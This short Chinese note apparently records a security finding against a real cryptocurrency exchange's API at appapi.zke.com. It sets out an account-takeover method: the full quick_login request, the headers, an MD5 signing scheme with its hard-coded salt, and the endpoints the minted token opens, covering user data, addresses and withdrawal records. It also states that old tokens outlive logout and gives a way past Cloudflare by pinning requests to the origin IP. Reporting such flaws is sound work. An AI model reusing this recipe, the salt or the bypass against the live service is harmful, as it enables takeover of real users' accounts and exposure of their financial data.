危害：一次泄露 = 改密也无法止损的账户接管。铸出 token 可访问 /fe-co-api/get_user_info、/fe-ex-api/addr/address_list_v2、/fe-ex-api/record/withdraw_list、/unified/common/user_info。另注意 /fe-co-api 本身不校验登出/改密状态（task#11 finding #340），旧 token 亦可继续用。

关键请求：
POST https://appapi.zke.com/unified/app-auth/user/quick_login
headers: exchange-client: app / code-source: flutter / Content-Type: application/json
body: {"quicktoken":"<32hex>","time":"<ms>","sign":"<md5(sorted(k+v)+jiaoyisuo@2017)>"}
resp: {"code":0,"data":{"token":"<64hex exchange-token>"}}

控制组：随机 32hex → {"code":104008,"msg":"Express login has expired..."}。
坑：必须 --noproxy 并 --resolve 到源站 13.113.110.183 保留 Host，否则 CF 会拦；quick_login 只需 time+sign，不需要 Turnstile。